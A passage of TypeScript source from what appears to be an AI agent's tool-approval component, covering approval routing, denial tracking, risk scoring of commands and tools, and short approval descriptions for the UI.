        ...(opts?.clientTool ? { clientHosted: true } : {}),
        toolName,
        ...(mcp ? { mcp } : {}),
        args,
        description,
        riskLevel,
      };
      const origin = opts?.origin ? { origin: opts.origin } : {};
      const options = opts?.requireExplicitApproval
        ? { requireExplicitApproval: true, signal: opts.signal, ...origin }
        : opts?.signal
          ? { signal: opts.signal, ...origin }
          : opts?.origin
            ? origin
            : undefined;
      if (opts?.clientTool) {
        const { route, router } = opts.clientTool;
        const prompt = router?.resolveFor(route, request, options);
        result = prompt ? await prompt : { approved: false, failure: "owner_lost" };
        if (result.approved) result = { approved: true };
      } else {
        result = await this.approvalBackend.requestApproval(request, options);
      }
    } catch (err) {
      span.fail(err, { tool: toolName });
      this.emitApprovalEvent({
        observationId,
        phase: "resolved",
        toolName,
        riskLevel,
        error: err instanceof Error ? err.message : String(err),
        ...(opts?.sessionId ? { sessionId: opts.sessionId } : {}),
      });
      throw err;
    } finally {
      this.activeApprovalCount = Math.max(0, this.activeApprovalCount - 1);
      if (this.activeApprovalCount === 0) this.approvalStateListener?.(false, toolName);
    }

    if (result.approved) {
      this.denialTracker.recordSuccess(toolName);
    } else if (!result.failure || result.failure === "denied") {
      this.denialTracker.record(toolName);
    }
    this.emitApprovalEvent({
      observationId,
      phase: "resolved",
      toolName,
      riskLevel,
      approved: result.approved,
      ...(opts?.sessionId ? { sessionId: opts.sessionId } : {}),
    });

    span.end({
      tool: toolName,
      approved: result.approved,
      // `scope` is set by the interactive backend when the user picks
      // "for this session" / "for this project"; absent for one-shot answers.
      scope: (result as { scope?: string }).scope,
      reason: !result.approved ? (result as { reason?: string }).reason : undefined,
    });

    return result;
  }

  /** Get denial warning message if the model keeps getting denied. */
  getDenialWarning(toolName: string): string | undefined {
    if (this.denialTracker.shouldWarn(toolName)) {
      return this.denialTracker.getWarningMessage(toolName);
    }
    return undefined;
  }

  private isDangerousCommand(args: Record<string, unknown>): boolean {
    const command = String(args.command ?? "");
    return DANGEROUS_PATTERNS.some((p) => p.test(command));
  }

  private assessRisk(toolName: string, args: Record<string, unknown>): "low" | "medium" | "high" {
    // Whatever the tool is called ("Claude Code Bash", "Codex command"), a
    // command is judged by what it does.
    if (typeof args.command === "string" && this.isDangerousCommand(args)) return "high";
    if (toolName === "browser_act" && args.action === "request_approval") return "high";
    if (["Write", "Edit"].includes(toolName)) return "medium";
    if (toolName === "Bash") return "medium";
    if (toolName === "Panel") return args.action === "invoke" ? "medium" : "low";
    // Only genuinely read-only built-ins are "low" (the sole tier
    // AutoApprovalBackend approves with no delegate). Everything else —
    // crucially every MCP tool, which can delete records, send messages, or
    // deploy — defaults to "medium" so auto mode delegates it (UI prompt) or
    // fails closed, instead of blind-approving an unknown side-effecting tool.
    if (READ_ONLY_TOOLS.has(toolName)) return "low";
    return "medium";
  }

  /**
   * Short, human-friendly subtitle. The UI shows this under the tool title;
   * full args (command bodies, diffs, etc.) come from the args field, so this
   * stays compact — no truncation here, just a label.
   */
  private describeToolCall(
    toolName: string,
    args: Record<string, unknown>,
    mcp?: McpToolOrigin,
  ): string {
    if (mcp) return `MCP server ${JSON.stringify(mcp.server)}, tool ${JSON.stringify(mcp.tool)}`;
    switch (toolName) {
      case "browser_act":
        return args.action === "request_approval" ? String(args.summary) : toolName;
      case "Bash":
        return String(args.description ?? "Run shell command");
      case "Write":
        return `Create or overwrite ${args.file_path}`;
      case "Edit":
        return `Modify ${args.file_path}`;
      default:
        return toolName;
    }
  }
}
